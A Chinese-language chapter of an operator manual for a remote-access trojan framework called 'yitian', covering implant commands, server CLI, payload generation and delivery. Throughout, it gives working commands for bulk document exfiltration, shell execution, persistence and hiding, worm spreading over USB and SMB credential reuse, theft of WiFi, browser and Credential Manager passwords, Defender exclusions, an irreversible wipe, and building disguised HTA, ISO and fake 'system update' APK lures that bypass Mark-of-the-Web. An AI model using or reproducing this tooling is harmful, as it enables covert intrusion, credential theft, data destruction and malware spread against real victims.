> 所属：[完整使用手册](../manual.md) · 章节：命令参考（植入体命令、CLI、生成载荷、投递）

# 第三部分 · 命令参考

## 3.1 植入体命令（控制台终端）

### 侦察

| 命令 | 参数 | 说明 |
|---|---|---|
| `sysinfo` | — | 主机名/用户/系统/架构/PID/IP/CPU，JSON 输出 |
| `ps` | — | 进程列表 |
| `env` | — | 全部环境变量 |
| `ls` | `path=` | 列目录 |
| `cat` | `path=` | 读文件（≤2 MB） |
| `download` | `path=` | 下载到服务端 loot 目录 |
| `grab` | `patterns=` `root=` `max_mb=` `depth=` | 按通配符批量打包成 zip 回传 |
| `screenshot` | — | 截屏（PNG，需目标机有 PIL） |

`grab` 最省事，举例：

```
grab patterns="*.docx;*.xlsx;*.pdf" root=C:\Users\Administrator\Documents max_mb=100
```

一条命令把文档目录里所有 Office 和 PDF 打包拉回来。

### 文件操作

| 命令 | 参数 | 说明 |
|---|---|---|
| `cd` | `path=` | 切换工作目录 |
| `mkdir` | `path=` | 建目录 |
| `rm` | `path=` | 删文件或目录 |
| `upload` | `path=` `data=` | 上传文件（控制台会自动 base64） |

### 命令执行

| 命令 | 参数 | 说明 |
|---|---|---|
| `shell` | `cmd="..."` `timeout=` | 执行系统命令，流式回传 |

引号规则：命令里有空格必须用双引号包住。

```
shell cmd="ipconfig /all"
shell cmd="net user"
shell cmd="wmic product get name,version" timeout=120
```

### 驻留与隐蔽

| 命令 | 参数 | 说明 |
|---|---|---|
| `persist` | `method=` | 手动装持久化。一般不用，默认已自动装 |
| `unpersist` | — | 按痕迹清单精确回滚所有持久化 |
| `hide` | `dir=` | 迁移到隐藏目录 + 加 hidden/system 属性 + 重装持久化 + 删原件 |
| `packinfo` | — | 查看加壳/构建/驻留信息，JSON |

`unpersist` 读 `~/.yj_persist.json` 痕迹清单逐条回滚，做过什么就撤什么。

### 传播

| 命令 | 参数 | 说明 |
|---|---|---|
| `spread` | `mode=lan` | 扫本机 /24 网段存活主机 + 开放端口 |
| `spread` | `mode=usb` | 启动 U 盘插入监控，插上就自动投放副本 |
| `spread` | `mode=smb host= user= pass=` | 凭据复用 + 远程计划任务 |

`usb` 模式是常驻的：命令返回后监控线程还在跑，之后每次插 U 盘都会自动投放。

### 控制

| 命令 | 参数 | 说明 |
|---|---|---|
| `sleep` | `sleep=` `jitter=` | 调整轮询间隔 |
| `kill` | — | 结束进程，保留持久化（下次开机还会起来） |
| `selfdestruct` | — | 自毁：清持久化 + 删自身与隐藏副本 + 退出 |
| `help` | `topic=` | 打印命令参考，可按主题过滤 |

`kill` 和 `selfdestruct` 的区别：

- `kill` 关掉当前进程。自启动还在，重启机器又活
- `selfdestruct` 彻底消失。反取证跑一遍、拆驻留、删自身和所有副本、然后退出

### wipe 令牌按机器算

`wipe` 是不可逆的破坏性载荷，所以要求一个确认令牌，令牌不对植入体直接拒绝。

1.0.1 起令牌是 `WIPE-` + **本机** `host_uid` 前 8 位，在会话标题栏的 `hu:`
后面就能看到。此前按 `build_id` 算，同一份载荷投到几台机器上令牌完全一样——
勾错了机器也照清，且没有第二次机会。

多选下发时控制台会逐台核对令牌，对不上的列出来二次确认。这些机器
最后会被植入体拒绝（不会误伤），但白跑一趟不如在下发前拦下来。

老载荷（1.0.0）没有 `host_uid`，令牌仍按 `build_id` 算，控制台跳过核对，
交给植入体自己判。

### 能力扩展

基础版（`lite`）只带上面这些核心命令，其余靠运行时注入：

| 命令 | 参数 | 说明 |
|---|---|---|
| `packs` | — | 列出已加载的能力包 |
| `extend` | `action=list` | 同上 |
| `extend` | `action=load name=<包>` | 加载能力包，内存注入，不落盘 |
| `extend` | `action=unload name=<包>` | 卸载，命令从内存移除 |

7 个能力包：

| 包名 | 提供命令 | 内容 |
|---|---|---|
| `net` | `portscan` `arp` `netstat` `route` | 网络侦察 |
| `cred` | `wifi` `cmdkey` `browser` | WiFi 密码 / 凭据管理器 / 浏览器 Login Data |
| `av` | `av` `firewall` `defender` `exclude` | 杀软列表 / 防火墙 / Defender 排除项 |
| `ui` | `msgbox` `open` `wallpaper` | 弹窗 / 打开 URL / 换壁纸 |
| `spread` | `lan` `usb` `smb` | 横向传播 |
| `reg` | `regread` `regwrite` `regdel` | 注册表读写删 |
| `collect` | `collect` | 情报收集（主机/软件/自启动/服务/USB 历史/凭据线索） |

分包的原因：体积就是特征。核心能力全部内置在 153 KB 的壳里，
更大的能力按包下发、用完卸掉，不必让常驻样本一直背着全部代码。

## 3.2 服务端 CLI（PowerShell）

控制台能做的事 CLI 都能做，适合写脚本。

```powershell
# 看谁在线
python -m yitian.server.cli sessions

# 下发命令并等结果（-w）
python -m yitian.server.cli task <会话ID> shell cmd="whoami" -w

# 看某个任务的结果
python -m yitian.server.cli result 12

# 拉文件
python -m yitian.server.cli pull <会话ID> "C:\Users\Administrator\Desktop\报表.xlsx"

# 推文件
python -m yitian.server.cli push <会话ID> ".\本地工具.exe" "C:\Windows\Temp\t.exe"

# 批量打包拉回
python -m yitian.server.cli grab <会话ID> "*.docx;*.xlsx" -r "C:\Users" -m 200

# 一键情报收集（落盘 recon_*.json）
python -m yitian.server.cli collect <会话ID> -s all

# 看回收区
python -m yitian.server.cli loot

# 实时事件流
python -m yitian.server.cli watch

# 给会话注入能力包
python -m yitian.server.cli extend <会话ID> net -w
```

## 3.3 生成载荷（命令行方式）

### 先确认构建环境

三条轨道的依赖完全不同，缺了会编译失败。服务端本身不需要这些，
只有真的要生成对应载荷时才需要。

**C# 轨（`--lang cs`）**

| 需要 | 说明 |
|---|---|
| .NET Framework 4.0 编译器 | `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe`，Win10/11 自带 |
| nuget 引用程序集 | 跑 `python tools\install_refs.py` 下载一次，放在 `refs\` 下 |

> csc 只到 C# 5，没有 async/await、字符串插值、`nameof`。改 `yitian\server\cs\*.cs`
> 时注意语法，不然报一堆 CS 错误。

**Linux 轨（`--lang linux`）**

不需要任何构建工具，产出就是一个单文件 `.py`。目标机有 `python3` 就能跑。

**Android 轨（`--lang apk`）**

| 需要 | 说明 |
|---|---|
| Android SDK | 设 `ANDROID_HOME`，或放 `C:\yj_android\sdk`。**路径必须是纯 ASCII**——aapt2 不支持中文路径，`H:\工具\sdk` 这种会直接失败 |
| JDK 11+ | `javac` 要在 `PATH` 里 |
| 签名 keystore | 首次用 `keytool` 生成 `android.jks` 和 `android.jks.pass`（后者只存密码）。两个文件都不入库，各自准备 |

生成签名用的 keystore：

```powershell
keytool -genkeypair -v -keystore android.jks -alias yj -keyalg RSA `
        -keysize 2048 -validity 10000 -storepass 你的密码 -keypass 你的密码 `
        -dname "CN=System, OU=Update, O=Microsoft, L=Redmond, S=WA, C=US"
"你的密码" | Out-File -Encoding ascii android.jks.pass
```

### 生成

```powershell
# 最简：C# 原生 exe，默认全对抗
python -m yitian.server.cli gen --host 192.168.1.10 --port 8443 --lang cs --name yj_01

# Linux 单文件 .py（curl|python3 一行命令，需目标机有 python3）
python -m yitian.server.cli gen --host 192.168.1.10 --lang linux --name yj_lin

# 安卓
python -m yitian.server.cli gen --host 192.168.1.10 --lang apk --pkg com.android.update --label "系统更新"

# HTTP beacon，睡 60 秒抖动 30%
python -m yitian.server.cli gen --host 192.168.1.10 --transport http --mode beacon --sleep 60 --jitter 30

# DNS 隧道
python -m yitian.server.cli gen --host 192.168.1.10 --transport dns --dns-domain cdn.yourdomain.com
```

常用构建参数

| 参数 | 作用 |
|---|---|
| `--host` / `--port` | 回连地址与端口（必填） |
| `--lang cs\|linux\|apk` | 植入体语言 |
| `--transport tcp\|http\|https\|dns` | 传输方式 |
| `--mode session\|beacon` | 长连接 / 轮询 |
| `--sleep` / `--jitter` | beacon 间隔与抖动 |
| `--name` | 内部名（默认随机） |
| `--icon` | 自定义图标 `.ico` |
| `--console` | 保留控制台窗口（仅调试用） |
| `--relay-port` | 该载荷可作 P2P 父节点，监听此端口转发子节点 |
| `--persist-method` | 指定持久化方式，默认 `auto` |
| `--debug` | 植入体开调试输出 |

## 3.4 投递文件

```powershell
# HTA，自动现场编译一个 C# 载荷塞进去
python -m yitian.server.cli deliver --kind hta --host 192.168.1.10 --name-display "报销单明细"

# ISO（绕过 Mark-of-the-Web，Win10/11 双击挂载）
python -m yitian.server.cli deliver --kind iso --host 192.168.1.10 --vol DATA --decoy "资料"

# 用现成的 exe
python -m yitian.server.cli deliver --kind scr --exe ".\yj_01.exe" --name-display "屏幕保护程序"
```

---

